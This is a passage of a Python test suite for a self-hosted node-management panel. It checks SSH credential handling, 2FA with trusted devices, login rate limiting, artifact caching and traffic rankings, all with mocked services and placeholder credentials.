        conn_k.execute("DELETE FROM sessions WHERE session = 'sess-rpc-reload-test'")
        conn_k.execute("DELETE FROM ping_tasks WHERE name IN ('CT-Test', 'CU-Test')")
        conn_k.commit()
        conn_k.close()

    def test_dl_artifact_whitelist_caching_and_install_script_ipv6_fallback(self):
        fake_elf = b"\x7fELF" + (b"A" * 70000)

        class _FakeDlResp:
            status = 200
            def __enter__(self): return self
            def __exit__(self, *a): return False
            def read(self): return fake_elf

        with mock.patch.object(self.srv_mod.urllib.request, "urlopen", return_value=_FakeDlResp()) as mock_dl:
            st, _, body = self._request("GET", "/api/node-mgr/dl/komari-agent-linux-amd64")
            self.assertEqual(st, 200)
            self.assertEqual(body, fake_elf)
            self.assertEqual(mock_dl.call_count, 1)

            # Second request must hit local $DATA_DIR/dl cache without upstream fetch
            st2, _, body2 = self._request("GET", "/api/node-mgr/dl/komari-agent-linux-amd64")
            self.assertEqual(st2, 200)
            self.assertEqual(body2, fake_elf)
            self.assertEqual(mock_dl.call_count, 1)

        # Non-whitelisted file must return 404 cleanly
        st_bad, _, _ = self._request("GET", "/api/node-mgr/dl/not-in-whitelist.bin")
        self.assertEqual(st_bad, 404)

        # Install script must contain Master IPv6 cache fallback for both sing-box and komari-agent
        st_sh, _, raw_sh = self._request("GET", "/install-node.sh")
        self.assertEqual(st_sh, 200)
        sh_txt = raw_sh.decode("utf-8")
        self.assertIn("/api/node-mgr/dl/komari-agent-linux-", sh_txt)
        self.assertIn("komari-agent.service", sh_txt)
        self.assertIn("IPv6-only", sh_txt)

    def test_ssh_verified_gating_and_targeted_component_auto_repair(self):
        import notifications as notif_mod
        import ssh_ops as ssh_mod

        suuid = "srv-auto-repair-test-001"
        conn_k = sqlite3.connect(self.srv_mod.KOMARI_DB)
        conn_k.execute(
            "INSERT OR REPLACE INTO sessions (session, expires) VALUES ('sess-auto-repair-test', '2099-12-31T00:00:00Z')"
        )
        conn_k.execute(
            "INSERT OR REPLACE INTO clients (uuid, token, name, ipv4, region) VALUES (?, 'tok-ar-001', 'AutoRepairNode', '198.51.100.88', '🇭🇰')",
            (suuid,),
        )
        conn_k.commit()
        conn_k.close()

        headers = {"Cookie": "session_token=sess-auto-repair-test"}
        try:
            # 1. Saving SSH without prior successful test leaves verified=False, auto_repair=False
            st_save, _, b_save = self._request(
                "POST",
                "/api/node-mgr/servers/ssh/save",
                body={
                    "server_uuid": suuid,
                    "host": "198.51.100.88",
                    "port": 22,
                    "username": "root",
                    "auth_type": "password",
                    "secret": "initial-pass-123",
                    "auto_repair": True,
                },
                headers=headers,
            )
            self.assertEqual(st_save, 200)
            d_save = json.loads(b_save.decode("utf-8"))
            self.assertTrue(d_save["ssh"]["ssh_configured"])
            self.assertFalse(d_save["ssh"]["ssh_verified"])
            self.assertFalse(d_save["ssh"]["ssh_auto_repair"])

            # 2. Cannot enable auto-repair before SSH connectivity is verified
            st_deny, _, b_deny = self._request(
                "POST",
                "/api/node-mgr/servers/ssh/auto-repair",
                body={"server_uuid": suuid, "enabled": True},
                headers=headers,
            )
            self.assertEqual(st_deny, 400)
            self.assertIn("测试连接", json.loads(b_deny.decode("utf-8"))["error"])

            # 3. Mocked SSH connection test succeeds -> marks ssh_verified=True and unlocks switch
            with mock.patch.object(ssh_mod, "_run_ssh_command_pty", return_value=(0, "__KOMARI_SSH_OK__\n")):
                st_test, _, b_test = self._request(
                    "POST",
                    "/api/node-mgr/servers/ssh/test",
                    body={"server_uuid": suuid, "host": "198.51.100.88", "port": 22, "username": "root", "unblock_host": False},
                    headers=headers,
                )
            self.assertEqual(st_test, 200)
            self.assertTrue(json.loads(b_test.decode("utf-8")).get("ssh_verified"))

            # Now enabling auto-repair succeeds
            st_en, _, b_en = self._request(
                "POST",
                "/api/node-mgr/servers/ssh/auto-repair",
                body={"server_uuid": suuid, "enabled": True},
                headers=headers,
            )
            self.assertEqual(st_en, 200)
            d_en = json.loads(b_en.decode("utf-8"))
            self.assertTrue(d_en["ssh"]["ssh_verified"])
            self.assertTrue(d_en["ssh"]["ssh_auto_repair"])

            # Saving an unverified credential edit resets verified=False and auto_repair=False
            st_mod, _, b_mod = self._request(
                "POST",
                "/api/node-mgr/servers/ssh/save",
                body={
                    "server_uuid": suuid,
                    "host": "198.51.100.88",
                    "port": 2222,
                    "username": "root",
                    "auth_type": "password",
                    "secret": "changed-pass-456",
                },
                headers=headers,
            )
            self.assertEqual(st_mod, 200)
            d_mod = json.loads(b_mod.decode("utf-8"))
            self.assertFalse(d_mod["ssh"]["ssh_verified"])
            self.assertFalse(d_mod["ssh"]["ssh_auto_repair"])

            # Re-verify port 2222 and enable auto-repair for targeted repair tests
            with mock.patch.object(ssh_mod, "_run_ssh_command_pty", return_value=(0, "__KOMARI_SSH_OK__\n")):
                st_test2, _, _ = self._request(
                    "POST",
                    "/api/node-mgr/servers/ssh/test",
                    body={"server_uuid": suuid, "host": "198.51.100.88", "port": 2222, "username": "root", "unblock_host": False},
                    headers=headers,
                )
            self.assertEqual(st_test2, 200)
            ok_ar, _, _ = ssh_mod.set_ssh_auto_repair(suuid, True)
            self.assertTrue(ok_ar)

            # 4. Targeted component auto-repair tests
            state = {}
            get_st = lambda k, d="": state.get(k, d)
            set_st = lambda k, v: state.__setitem__(k, v)

            with mock.patch.object(ssh_mod, "is_deploy_running", return_value=False), \
                 mock.patch.object(ssh_mod, "start_remote_deploy", return_value=(True, "dep-ar-1", None)) as mock_dep, \
                 mock.patch.object(notif_mod, "dispatch_notification"), \
                 mock.patch.object(notif_mod.config, "DOMAIN", "master.example.com"):

                # 4a. Sing-box offline only -> requires 2 consecutive checks, repairs ONLY Sing-box
                srv_sb_down = {
                    "uuid": suuid,
                    "name": "AutoRepairNode",
                    "token": "tok-ar-001",
                    "ssh_configured": True,
                    "ssh_verified": True,
                    "ssh_auto_repair": True,
                    "probe_online": True,
                    "singbox_installed": True,
                    "singbox_online": False,
                    "has_realm": False,
                    "realm_online": False,
                }
                # Check 1 -> debounce only
                notif_mod._maybe_trigger_component_auto_repair(srv_sb_down, False, 10000, get_st, set_st)
                self.assertEqual(mock_dep.call_count, 0)
                # Check 2 -> triggers Sing-box-only repair
                notif_mod._maybe_trigger_component_auto_repair(srv_sb_down, False, 10060, get_st, set_st)
                self.assertEqual(mock_dep.call_count, 1)
                kw = mock_dep.call_args.kwargs
                self.assertTrue(kw["skip_probe"])
                self.assertFalse(kw["skip_singbox"])
                self.assertFalse(kw["with_realm"])

                # 4b. Cooldown prevents immediate re-trigger within 900s
                notif_mod._maybe_trigger_component_auto_repair(srv_sb_down, False, 10120, get_st, set_st)
                self.assertEqual(mock_dep.call_count, 1)

                # 4c. Realm offline only (after cooldown) -> repairs ONLY Realm
                state[f"repair_last_ts:{suuid}"] = "1000"
                srv_realm_down = dict(srv_sb_down, singbox_online=True, has_realm=True, realm_online=False)
                notif_mod._maybe_trigger_component_auto_repair(srv_realm_down, False, 12000, get_st, set_st)
                notif_mod._maybe_trigger_component_auto_repair(srv_realm_down, False, 12060, get_st, set_st)
                self.assertEqual(mock_dep.call_count, 2)
                kw_r = mock_dep.call_args.kwargs
                self.assertTrue(kw_r["skip_probe"])
                self.assertTrue(kw_r["skip_singbox"])
                self.assertTrue(kw_r["with_realm"])

                # 4d. Probe offline only (outside grace) -> repairs ONLY Probe
                state[f"repair_last_ts:{suuid}"] = "1000"
                srv_probe_down = dict(srv_sb_down, probe_online=False, singbox_online=True, has_realm=False)
                # During grace window, probe offline is ignored
                notif_mod._maybe_trigger_component_auto_repair(srv_probe_down, True, 14000, get_st, set_st)
                notif_mod._maybe_trigger_component_auto_repair(srv_probe_down, True, 14060, get_st, set_st)
                self.assertEqual(mock_dep.call_count, 2)
                # Outside grace window -> triggers probe-only repair
                notif_mod._maybe_trigger_component_auto_repair(srv_probe_down, False, 14120, get_st, set_st)
                notif_mod._maybe_trigger_component_auto_repair(srv_probe_down, False, 14180, get_st, set_st)
                self.assertEqual(mock_dep.call_count, 3)
                kw_p = mock_dep.call_args.kwargs
                self.assertFalse(kw_p["skip_probe"])
                self.assertTrue(kw_p["skip_singbox"])
                self.assertFalse(kw_p["with_realm"])

                # 4e. Circuit breaker after AUTO_REPAIR_MAX_STREAK failures stops further auto-repairs
                state[f"repair_err_streak:{suuid}"] = str(notif_mod.AUTO_REPAIR_MAX_STREAK)
                state[f"repair_last_ts:{suuid}"] = "1000"
                notif_mod._maybe_trigger_component_auto_repair(srv_sb_down, False, 16000, get_st, set_st)
                notif_mod._maybe_trigger_component_auto_repair(srv_sb_down, False, 16060, get_st, set_st)
                self.assertEqual(mock_dep.call_count, 3)
        finally:
            ssh_mod.clear_ssh_credentials(suuid)
            conn_k = sqlite3.connect(self.srv_mod.KOMARI_DB)
            conn_k.execute("DELETE FROM sessions WHERE session = 'sess-auto-repair-test'")
            conn_k.execute("DELETE FROM clients WHERE uuid = ?", (suuid,))
            conn_k.commit()
            conn_k.close()

    def test_ssh_key_normalization_passphrase_and_import_compat(self):
        import ssh_ops as ssh_mod

        suuid = "srv-key-compat-test-001"
        conn_k = sqlite3.connect(self.srv_mod.KOMARI_DB)
        conn_k.execute(
            "INSERT OR REPLACE INTO sessions (session, expires) VALUES ('sess-key-compat', '2099-12-31T00:00:00Z')"
        )
        conn_k.execute(
            "INSERT OR REPLACE INTO clients (uuid, token, name, ipv4, region) VALUES (?, 'tok-kc-001', 'KeyNode', '198.51.100.99', '🇯🇵')",
            (suuid,),
        )
        conn_k.commit()
        conn_k.close()
        headers = {"Cookie": "session_token=sess-key-compat"}

        try:
            # 1. Public key accidentally pasted must be rejected with clear hint
            st_pub, _, b_pub = self._request(
                "POST",
                "/api/node-mgr/servers/ssh/save",
                body={
                    "server_uuid": suuid,
                    "host": "198.51.100.99",
                    "port": 22,
                    "username": "root",
                    "auth_type": "key",
                    "secret": "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockPubKey user@host",
                },
                headers=headers,
            )
            self.assertEqual(st_pub, 400)
            self.assertIn("公钥", json.loads(b_pub.decode("utf-8"))["error"])

            # 2. PuTTY .ppk must be rejected with clear conversion instruction
            st_ppk, _, b_ppk = self._request(
                "POST",
                "/api/node-mgr/servers/ssh/save",
                body={
                    "server_uuid": suuid,
                    "host": "198.51.100.99",
                    "port": 22,
                    "username": "root",
                    "auth_type": "key",
                    "secret": "PuTTY-User-Key-File-2: ssh-rsa\nEncryption: none\n",
                },
                headers=headers,
            )
            self.assertEqual(st_ppk, 400)
            self.assertIn(".ppk", json.loads(b_ppk.decode("utf-8"))["error"])

            # 3. BOM + quotes + literal \n key with passphrase normalizes & saves cleanly
            messy_key = '"\ufeff-----BEGIN RSA PRIVATE KEY-----\\nMIIBOgIBAAJBALeFakeBody==\\n-----END RSA PRIVATE KEY-----"'
            kp_secret = "KeyPass#2026"
            st_ok, _, b_ok = self._request(
                "POST",
                "/api/node-mgr/servers/ssh/save",
                body={
                    "server_uuid": suuid,
                    "host": "198.51.100.99",
                    "port": 22,
                    "username": "ubuntu",
                    "auth_type": "key",
                    "secret": messy_key,
                    "passphrase": kp_secret,
                },
                headers=headers,
            )
            self.assertEqual(st_ok, 200)
            d_ok = json.loads(b_ok.decode("utf-8"))
            self.assertTrue(d_ok["ssh"]["ssh_has_passphrase"])
            self.assertNotIn(kp_secret, b_ok.decode("utf-8"))

            # Verify temp key file contains ONLY clean PEM/OpenSSH text, never JSON/passphrase
            creds = ssh_mod.get_ssh_credentials_internal(suuid)
            self.assertTrue(creds["has_passphrase"])
            key_path = ssh_mod._write_temp_key_file(creds["secret"])
            try:
                with open(key_path, "r", encoding="utf-8") as kf:
                    written = kf.read()
                self.assertTrue(written.startswith("-----BEGIN RSA PRIVATE KEY-----\n"))
                self.assertTrue(written.endswith("-----END RSA PRIVATE KEY-----\n"))
                self.assertNotIn(kp_secret, written)
            finally:
                os.unlink(key_path)

            # 4. _build_ssh_argv handles legacy ssh-rsa algorithms and BatchMode vs passphrase
            argv_nopass = ssh_mod._build_ssh_argv("198.51.100.99", 22, "ubuntu", "key", key_path="/tmp/k", has_passphrase=False)
            self.assertIn("BatchMode=yes", argv_nopass)
            self.assertIn("PubkeyAcceptedAlgorithms=+ssh-rsa", argv_nopass)
            self.assertIn("HostKeyAlgorithms=+ssh-rsa", argv_nopass)

            argv_withpass = ssh_mod._build_ssh_argv("198.51.100.99", 22, "ubuntu", "key", key_path="/tmp/k", has_passphrase=True)
            self.assertNotIn("BatchMode=yes", argv_withpass)
            self.assertIn("PubkeyAcceptedAlgorithms=+ssh-rsa", argv_withpass)

            # 5. Live PTY passphrase prompt feeds passphrase (NOT raw key) and redacts secret from output
            rc, out = ssh_mod._run_ssh_command_pty(
                ["/bin/sh", "-c"],
                'printf "Enter passphrase for key: "; IFS= read -r p; if [ "$p" = "KeyPass#2026" ]; then echo "__KOMARI_SSH_OK__:$p"; else echo "FAIL"; fi',
                "key",
                creds["secret"],
                timeout=5,
            )
            self.assertEqual(rc, 0)
            self.assertIn("__KOMARI_SSH_OK__:***", out)
            self.assertNotIn(kp_secret, out)
        finally:
            ssh_mod.clear_ssh_credentials(suuid)
            conn_k = sqlite3.connect(self.srv_mod.KOMARI_DB)
            conn_k.execute("DELETE FROM sessions WHERE session = 'sess-key-compat'")
            conn_k.execute("DELETE FROM clients WHERE uuid = ?", (suuid,))
            conn_k.commit()
            conn_k.close()

    def test_2fa_ui_login_hardening_and_admin_auth_rate_limit(self):
        # 1. Frontend & Nginx hardening checks
        with open(os.path.join(REPO_ROOT, "admin-spa", "index.html"), "r", encoding="utf-8") as f:
            html = f.read()
        for tok in ["login2faCode", "loginTrustDevice", "/api/node-mgr/admin/login", "/api/admin/2fa/generate", "/api/admin/2fa/enable", "/api/admin/2fa/disable", "/api/admin/update/user"]:
            self.assertIn(tok, html)

        with open(os.path.join(REPO_ROOT, "conf", "komari-ratelimit.conf"), "r", encoding="utf-8") as f:
            rl_conf = f.read()
        self.assertIn("komari_login_limit", rl_conf)
        with open(os.path.join(REPO_ROOT, "conf", "nginx-komari.conf"), "r", encoding="utf-8") as f:
            ngx_conf = f.read()
        self.assertIn("location = /api/login", ngx_conf)
        self.assertIn("location = /api/node-mgr/admin/login", ngx_conf)
        self.assertIn("limit_req zone=komari_login_limit", ngx_conf)
        with open(os.path.join(REPO_ROOT, "conf", "komari.service"), "r", encoding="utf-8") as f:
            svc_conf = f.read()
        self.assertIn("-l 127.0.0.1:25774", svc_conf)

        # 2. Explicit invalid X-Admin-Token guesses must throttle to 429 and record failure
        attacker_ip = "198.51.100.222"
        self.srv_mod._ADMIN_AUTH_FAILS.clear()
        with mock.patch.object(self.srv_mod, "record_token_failure") as mock_rec:
            statuses = []
            for i in range(9):
                st, _, _ = self._request(
                    "GET",
                    "/api/node-mgr/servers",
                    headers={"X-Real-IP": attacker_ip, "X-Admin-Token": f"bad-tok-{i}"},
                )
                statuses.append(st)
            self.assertEqual(statuses[:7], [401] * 7)
            self.assertEqual(statuses[7], 429)
            self.assertEqual(statuses[8], 429)
            self.assertGreaterEqual(mock_rec.call_count, 8)
            mock_rec.assert_called_with(attacker_ip)
        self.srv_mod._ADMIN_AUTH_FAILS.clear()

    def test_trusted_device_2fa_bypass_issue_list_and_revoke(self):
        import hashlib, base64
        admin_uuid = "admin-td-uuid-001"
        admin_user = "admin_td"
        admin_pwd = "StrongPass#2026"
        pwd_hash = base64.b64encode(hashlib.sha256(admin_pwd.encode("utf-8")).digest()).decode("utf-8")

        conn_k = sqlite3.connect(self.srv_mod.KOMARI_DB)
        conn_k.execute(
            "INSERT OR REPLACE INTO users (uuid, username, passwd, two_factor) VALUES (?, ?, ?, ?)",
            (admin_uuid, admin_user, pwd_hash, "JBSWY3DPEHPK3PXP"),
        )
        conn_k.commit()
        conn_k.close()

        self.srv_mod._ADMIN_LOGIN_FAILS.clear()
        try:
            # 1. Wrong password -> 401 without requires_2fa leak
            st_bad, _, b_bad = self._request(
                "POST",
                "/api/node-mgr/admin/login",
                body={"username": admin_user, "password": "wrong-password"},
                headers={"X-Real-IP": "198.51.100.50"},
            )
            self.assertEqual(st_bad, 401)
            self.assertFalse(json.loads(b_bad.decode("utf-8")).get("requires_2fa", False))

            # 2. Right password, unfamiliar device, no 2fa_code -> 401 requires_2fa=True
            st_req2fa, _, b_req2fa = self._request(
                "POST",
                "/api/node-mgr/admin/login",
                body={"username": admin_user, "password": admin_pwd},
                headers={"X-Real-IP": "198.51.100.50"},
            )
            self.assertEqual(st_req2fa, 401)
            self.assertTrue(json.loads(b_req2fa.decode("utf-8")).get("requires_2fa"))

            # 3. Verify 2fa_code via mocked Komari Core with trust_device=True -> sets HttpOnly trusted cookie
            class _FakeKomariLoginResp:
                def __init__(self):
                    self._raw = b'{"status":"ok"}'
                    self.headers = self
                def get_all(self, key):
                    if key.lower() == "set-cookie":
                        return ["session_token=komari-sess-td-001; Path=/; HttpOnly"]
                    return []
                def __enter__(self): return self
                def __exit__(self, *a): return False
                def read(self): return self._raw

            with mock.patch.object(self.srv_mod.urllib.request, "urlopen", return_value=_FakeKomariLoginResp()):
                st_ok, h_ok, b_ok = self._request(
                    "POST",
                    "/api/node-mgr/admin/login",
                    body={"username": admin_user, "password": admin_pwd, "2fa_code": "123456", "trust_device": True},
                    headers={"X-Real-IP": "198.51.100.50", "User-Agent": "Mozilla/5.0 Chrome/120.0 Windows NT 10.0"},
                )
            self.assertEqual(st_ok, 200)
            d_ok = json.loads(b_ok.decode("utf-8"))
            self.assertTrue(d_ok["trusted_device_saved"])
            set_cookie_hdr = h_ok.get("set-cookie", "")
            self.assertIn("session_token=komari-sess-td-001", set_cookie_hdr)
            self.assertIn("komari_trusted_device=", set_cookie_hdr)
            self.assertIn("HttpOnly", set_cookie_hdr)

            # Extract komari_trusted_device cookie value
            td_cookie = ""
            for part in set_cookie_hdr.split("komari_trusted_device=")[1:]:
                td_cookie = part.split(";", 1)[0].strip()
                break
            self.assertTrue(len(td_cookie) >= 20)

            # 4. Re-login from a different IP (e.g. mobile/new ISP) with same trusted device cookie -> skips 2FA!
            # Test Komari Go Core returning HTTP 401 {"message":"2FA code is required"} even with non-SHA256 hash
            import io
            import urllib.error
            conn_h = sqlite3.connect(self.srv_mod.KOMARI_DB)
            conn_h.execute("UPDATE users SET passwd = 'non-sha256-komari-native-hash' WHERE uuid = ?", (admin_uuid,))
            conn_h.commit()
            conn_h.close()

            def _raise_2fa_req(*a, **kw):
                raise urllib.error.HTTPError(
                    "http://127.0.0.1:25774/api/login",
                    401,
                    "Unauthorized",
                    {},
                    io.BytesIO(b'{"status":"error","message":"2FA code is required"}'),
                )

            with mock.patch.object(self.srv_mod.urllib.request, "urlopen", side_effect=_raise_2fa_req):
                st_bypass, h_bypass, b_bypass = self._request(
                    "POST",
                    "/api/node-mgr/admin/login",
                    body={"username": admin_user, "password": admin_pwd},
                    headers={
                        "X-Real-IP": "198.51.100.77",
                        "Cookie": f"komari_trusted_device={td_cookie}",
                    },
                )
            conn_h = sqlite3.connect(self.srv_mod.KOMARI_DB)
            conn_h.execute("UPDATE users SET passwd = ? WHERE uuid = ?", (pwd_hash, admin_uuid))
            conn_h.commit()
            conn_h.close()
            self.assertEqual(st_bypass, 200)
            d_bypass = json.loads(b_bypass.decode("utf-8"))
            self.assertTrue(d_bypass["trusted_bypass_2fa"])
            sc_bypass = h_bypass.get("set-cookie", "")
            self.assertIn("session_token=", sc_bypass)
            sess_issued = sc_bypass.split("session_token=", 1)[1].split(";", 1)[0].strip()

            # Issued session_token works for authenticated admin endpoints AND lists trusted device
            st_list, _, b_list = self._request(
                "GET",
                "/api/node-mgr/admin/trusted-devices",
                headers={"Cookie": f"session_token={sess_issued}; komari_trusted_device={td_cookie}"},
            )
            self.assertEqual(st_list, 200)
            d_list = json.loads(b_list.decode("utf-8"))
            self.assertTrue(d_list["current_trusted"])
            self.assertEqual(len(d_list["devices"]), 1)
            self.assertNotIn("token_hash", b_list.decode("utf-8"))
            dev_id = d_list["devices"][0]["device_id"]

            # 5. Revoke trusted device -> old cookie can no longer bypass 2FA
            st_rev, h_rev, b_rev = self._request(
                "POST",
                "/api/node-mgr/admin/trusted-devices/revoke",
                body={"device_id": dev_id},
                headers={
                    "Origin": f"http://127.0.0.1:{self.port}",
                    "Cookie": f"session_token={sess_issued}; komari_trusted_device={td_cookie}",
                },
            )
            self.assertEqual(st_rev, 200)
            self.assertTrue(json.loads(b_rev.decode("utf-8"))["current_revoked"])
            self.assertIn("Max-Age=0", h_rev.get("set-cookie", ""))

            st_after, _, b_after = self._request(
                "POST",
                "/api/node-mgr/admin/login",
                body={"username": admin_user, "password": admin_pwd},
                headers={"X-Real-IP": "198.51.100.77", "Cookie": f"komari_trusted_device={td_cookie}"},
            )
            self.assertEqual(st_after, 401)
            self.assertTrue(json.loads(b_after.decode("utf-8")).get("requires_2fa"))

            # 6. Rate limiting on /api/node-mgr/admin/login triggers 429 after 10 failures
            rl_ip = "198.51.100.240"
            last_st = None
            for _ in range(11):
                last_st, _, _ = self._request(
                    "POST",
                    "/api/node-mgr/admin/login",
                    body={"username": admin_user, "password": "bad"},
                    headers={"X-Real-IP": rl_ip},
                )
            self.assertEqual(last_st, 429)
        finally:
            self.srv_mod._ADMIN_LOGIN_FAILS.clear()
            conn_k = sqlite3.connect(self.srv_mod.KOMARI_DB)
            conn_k.execute("DELETE FROM sessions WHERE uuid = ?", (admin_uuid,))
            conn_k.execute("DELETE FROM users WHERE uuid = ?", (admin_uuid,))
            conn_k.commit()
            conn_k.close()


    def test_traffic_period_rankings_ledger_nic_reboot_and_api(self):
        import traffic
        from datetime import datetime, timedelta

        now_dt = datetime(2026, 12, 3, 14, 30, 0)
        yest_dt = now_dt - timedelta(days=1)
        prev_month_dt = datetime(2026, 11, 20, 10, 0, 0)
        today_key = now_dt.strftime("%Y-%m-%d")
        yest_key = yest_dt.strftime("%Y-%m-%d")
        month_key = now_dt.strftime("%Y-%m")
        prev_month_key = prev_month_dt.strftime("%Y-%m")

        conn = sqlite3.connect(self.srv_mod.NODES_DB)
        try:
            traffic._ensure_period_traffic_tables(conn)
            c = conn.cursor()
            # Clean slate for period tables during test
            c.execute("DELETE FROM traffic_period_usage")
            c.execute("DELETE FROM server_nic_checkpoints")
            # Seed yesterday and previous-month user/node/nic entries
            traffic._add_period_traffic_rows(c, "user", "1", total_delta=5000, now_dt=yest_dt)
            traffic._add_period_traffic_rows(c, "node", "srv-uuid-2", total_delta=9000, now_dt=yest_dt)
            traffic._add_period_traffic_rows(c, "nic", "srv-uuid-1", up_delta=1000, down_delta=2000, now_dt=prev_month_dt)
            # Pre-seed an existing NIC checkpoint for srv-uuid-1 so deltas are incremental from last_raw
            c.execute(
                "INSERT OR REPLACE INTO server_nic_checkpoints (server_uuid, last_raw_up, last_raw_down) VALUES (?, ?, ?)",
                ("srv-uuid-1", 10000, 20000),
            )
            conn.commit()
        finally:
            conn.close()

        # 1. NIC sampling: normal increase (+1500 up, +2500 down)
        traffic.sample_nic_traffic_deltas([("srv-uuid-1", 11500, 22500, 11500, 22500)], now_dt=now_dt)
        # 2. Probe glitch 0/0 while offline should NOT reset checkpoint downward
        traffic.sample_nic_traffic_deltas([("srv-uuid-1", 0, 0, 0, 0)], now_dt=now_dt)
        # 3. Simulated reboot reset (cur < last_raw): adds cur raw as new delta (+400 up, +600 down)
        traffic.sample_nic_traffic_deltas([("srv-uuid-1", 400, 600, 11900, 23100)], now_dt=now_dt)

        # Verify today's NIC delta for srv-uuid-1 = (1500+400) + (2500+600) = 5000 bytes
        conn = sqlite3.connect(self.srv_mod.NODES_DB)
        try:
            row_day = conn.execute(
                "SELECT up_bytes, down_bytes, total_bytes FROM traffic_period_usage WHERE period_type='day' AND period_key=? AND scope_type='nic' AND entity_id='srv-uuid-1'",
                (today_key,),
            ).fetchone()
            self.assertEqual(row_day, (1900, 3100, 5000))
        finally:
            conn.close()

        # Check yesterday's ranking isolation
        r_yest = traffic.get_traffic_rankings(
            period_type="day",
            period_key=yest_key,
            live_servers=[
                {"uuid": "srv-uuid-1", "name": "Test-SG", "traffic_total": 999999, "node_traffic_total": 100},
                {"uuid": "srv-uuid-2", "name": "Test-HK", "traffic_total": 0, "node_traffic_total": 0},
            ],
            users_list=[{"id": 1, "name": "u1", "username": "u1", "traffic_used_bytes": 999999, "traffic_limit_bytes": 0}],
            now_dt=now_dt,
        )
        self.assertEqual(r_yest["period_key"], yest_key)
        self.assertFalse(r_yest["is_current_period"])
        self.assertEqual(r_yest["node"]["total_bytes"], 9000)
        self.assertEqual(r_yest["user"]["total_bytes"], 5000)
        self.assertIn(today_key, r_yest["available_days"])
        self.assertIn(yest_key, r_yest["available_days"])
        self.assertIn(prev_month_key, r_yest["available_months"])
        self.assertIn(month_key, r_yest["available_months"])

        # API enforcement & payload check
        st_unauth, _, _ = self._request(
            "GET",
            "/api/node-mgr/traffic/rankings?period=day",
            headers={"X-Forwarded-For": "203.0.113.99"},
        )
        self.assertEqual(st_unauth, 401)

        admin_hdrs = {"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key}
        for ptype in ("day", "month"):
            st_ok, _, raw_ok = self._request("GET", f"/api/node-mgr/traffic/rankings?period={ptype}", headers=admin_hdrs)
            self.assertEqual(st_ok, 200)
            data = json.loads(raw_ok.decode("utf-8"))
            self.assertTrue(data["ok"])
            self.assertEqual(data["period_type"], ptype)
            self.assertIn("nic", data)
            self.assertIn("node", data)
            self.assertIn("user", data)
            self.assertIsInstance(data["available_days"], list)
            self.assertIsInstance(data["available_months"], list)

    def test_frontend_contains_traffic_period_ranking_controls(self):
        html_path = os.path.join(REPO_ROOT, "admin-spa", "index.html")
        with open(html_path, "r", encoding="utf-8") as f:
            html = f.read()
        for token in (
            'id="btnPeriodDay"',
            'id="btnPeriodMonth"',
            'id="trafficPeriodSelect"',
            "function switchTrafficPeriod",
            "async function loadTrafficRankings",
            "/api/node-mgr/traffic/rankings",
        ):
            self.assertIn(token, html)


    def test_agent_sync_script_bash_and_python_syntax_valid(self):
        import ast
        import subprocess
        from agent_script import build_node_sync_script

        sync_sh = build_node_sync_script("https://example.com", "agent-tok-1")
        self.assertIn("komari-pro-node-sync", sync_sh)
        self.assertIn("PY_TRAFFIC_EOF", sync_sh)

        # Verify generated shell script passes bash -n syntax validation
        res = subprocess.run(["bash", "-n"], input=sync_sh, text=True, capture_output=True)
        self.assertEqual(res.returncode, 0, f"bash -n failed: {res.stderr}")

        # Verify embedded Python traffic reporter parses cleanly without SyntaxError
        marker = "<< 'PY_TRAFFIC_EOF' >/dev/null 2>&1 || true\n"
        self.assertIn(marker, sync_sh)
        py_src = sync_sh.split(marker, 1)[1].split("\nPY_TRAFFIC_EOF\n", 1)[0]
        ast.parse(py_src)

        # Verify live /api/node-mgr/agent/sync-script endpoint returns the valid script
        st, _, raw = self._request(
            "GET",
            "/api/node-mgr/agent/sync-script",
            headers={"X-Forwarded-For": "203.0.113.10", "X-Agent-Token": "agent-tok-1"},
        )
        self.assertEqual(st, 200)
        self.assertIn(b"PY_TRAFFIC_EOF", raw)

    def test_probe_freshness_timestamp_validation(self):
        import server_ops
        from datetime import datetime, timezone, timedelta

        now_dt = datetime.now(timezone.utc)
        fresh_iso = (now_dt - timedelta(seconds=10)).isoformat().replace("+00:00", "Z")
        stale_iso = (now_dt - timedelta(minutes=5)).isoformat().replace("+00:00", "Z")

        def _fake_urlopen(req, timeout=1):
            url = req.full_url if hasattr(req, "full_url") else str(req)
            if "srv-uuid-1" in url:
                payload = {"data": [{"updated_at": fresh_iso, "network": {"up": 1200, "down": 3400, "totalUp": 50000, "totalDown": 60000}}]}
            elif "srv-uuid-2" in url:
                payload = {"data": [{"updated_at": stale_iso, "network": {"up": 999, "down": 888, "totalUp": 70000, "totalDown": 80000}}]}
            else:
                payload = {"data": []}
            m = mock.MagicMock()
            m.read.return_value = json.dumps(payload).encode("utf-8")
            m.__enter__.return_value = m
            m.__exit__.return_value = False
            return m

        conn_hb = sqlite3.connect(self.srv_mod.NODES_DB)
        old_hb = conn_hb.execute("SELECT last_seen FROM agent_heartbeats WHERE token = 'agent-tok-2'").fetchone()
        conn_hb.execute("DELETE FROM agent_heartbeats WHERE token = 'agent-tok-2'")
        conn_hb.commit()
        conn_hb.close()
        try:
            with mock.patch.object(server_ops.urllib.request, "urlopen", side_effect=_fake_urlopen):
                res = server_ops.get_servers_with_stats()

            by_uuid = {s["uuid"]: s for s in res.get("servers", [])}
            self.assertTrue(by_uuid["srv-uuid-1"]["probe_online"])
            self.assertEqual(by_uuid["srv-uuid-1"]["in_rate"], 3400)
            self.assertEqual(by_uuid["srv-uuid-1"]["out_rate"], 1200)

            self.assertFalse(by_uuid["srv-uuid-2"]["probe_online"])
            self.assertFalse(by_uuid["srv-uuid-2"]["server_online"])
            self.assertEqual(by_uuid["srv-uuid-2"]["in_rate"], 0)
            self.assertEqual(by_uuid["srv-uuid-2"]["out_rate"], 0)
        finally:
            if old_hb:
                conn_hb = sqlite3.connect(self.srv_mod.NODES_DB)
                conn_hb.execute("INSERT OR REPLACE INTO agent_heartbeats (token, last_seen) VALUES ('agent-tok-2', ?)", (old_hb[0],))
                conn_hb.commit()
                conn_hb.close()

    def test_agent_traffic_state_unwritable_and_cold_start_safe(self):
        import re as _re, subprocess as _sub

        # Seed a clean user and check initial usage
        st_u0, _, raw_u0 = self._request(
            "GET",
            "/api/node-mgr/sub/users",
            headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
        )
        self.assertEqual(st_u0, 200)
        users_before = {u["id"]: int(u.get("traffic_used_bytes") or 0) for u in json.loads(raw_u0.decode("utf-8"))["users"]}
        uid = next(iter(users_before.keys()))
